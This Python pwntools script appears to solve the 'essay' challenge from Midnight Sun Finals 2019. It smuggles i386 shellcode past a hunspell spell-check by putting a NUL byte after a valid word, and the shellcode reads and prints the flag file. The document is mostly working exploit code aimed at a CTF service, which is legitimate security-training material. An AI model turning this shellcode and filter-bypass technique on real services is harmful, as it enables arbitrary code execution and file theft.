#!/usr/bin/env python3
"""CI solver for essay (Midnight Sun Finals 2019).

The service spell-checks the input word by word, then executes it as code.
libhunspell truncates a word at an embedded NUL, so `CAB\\x00<shellcode>` is
accepted as the word "CAB" yet the whole input (word + shellcode) is run.

The shellcode cat's /home/ctf/flag.txt. It avoids the five tokenizer
delimiters (space . , ! ?): the only one that would appear is the '.' in
"flag.txt", built on the stack as '/' and fixed to '.' at runtime.
"""
import sys
from pwn import *

context.arch = "i386"
context.os = "linux"

shellcode = asm(
    """
    xor eax, eax
    push eax                /* NUL terminator */
    push 0x7478742f         /* "/txt" (/ stands in for .) */
    push 0x67616c66         /* "flag" */
    dec byte ptr [esp+4]    /* 0x2f -> 0x2e : "flag.txt" */
    mov ebx, esp
    xor ecx, ecx            /* O_RDONLY */
    xor edx, edx
    mov al, 5               /* open */
    int 0x80
    mov ebx, eax            /* fd */
    mov ecx, esp            /* buf */
    mov dl, 0x60
    mov al, 3               /* read */
    int 0x80
    mov edx, eax
    mov bl, 1               /* stdout */
    mov ecx, esp
    mov al, 4               /* write */
    int 0x80
    mov al, 1               /* exit */
    int 0x80
    """
)

# "CAB" + NUL (hunspell sees the valid word "CAB"); \xc0 makes the stray
# `add al,al` from the 00 opcode harmless before the shellcode runs.
payload = b"CAB\x00\xc0" + shellcode
assert not (set(payload) & set(b" !,.?")), "payload has a tokenizer delimiter"
assert b"\n" not in payload, "payload has a newline (getline would truncate)"

host, port = sys.argv[1], int(sys.argv[2])
io = remote(host, port)
io.sendline(payload)
data = io.recvall(timeout=10)
sys.stdout.write(data.decode("latin1"))
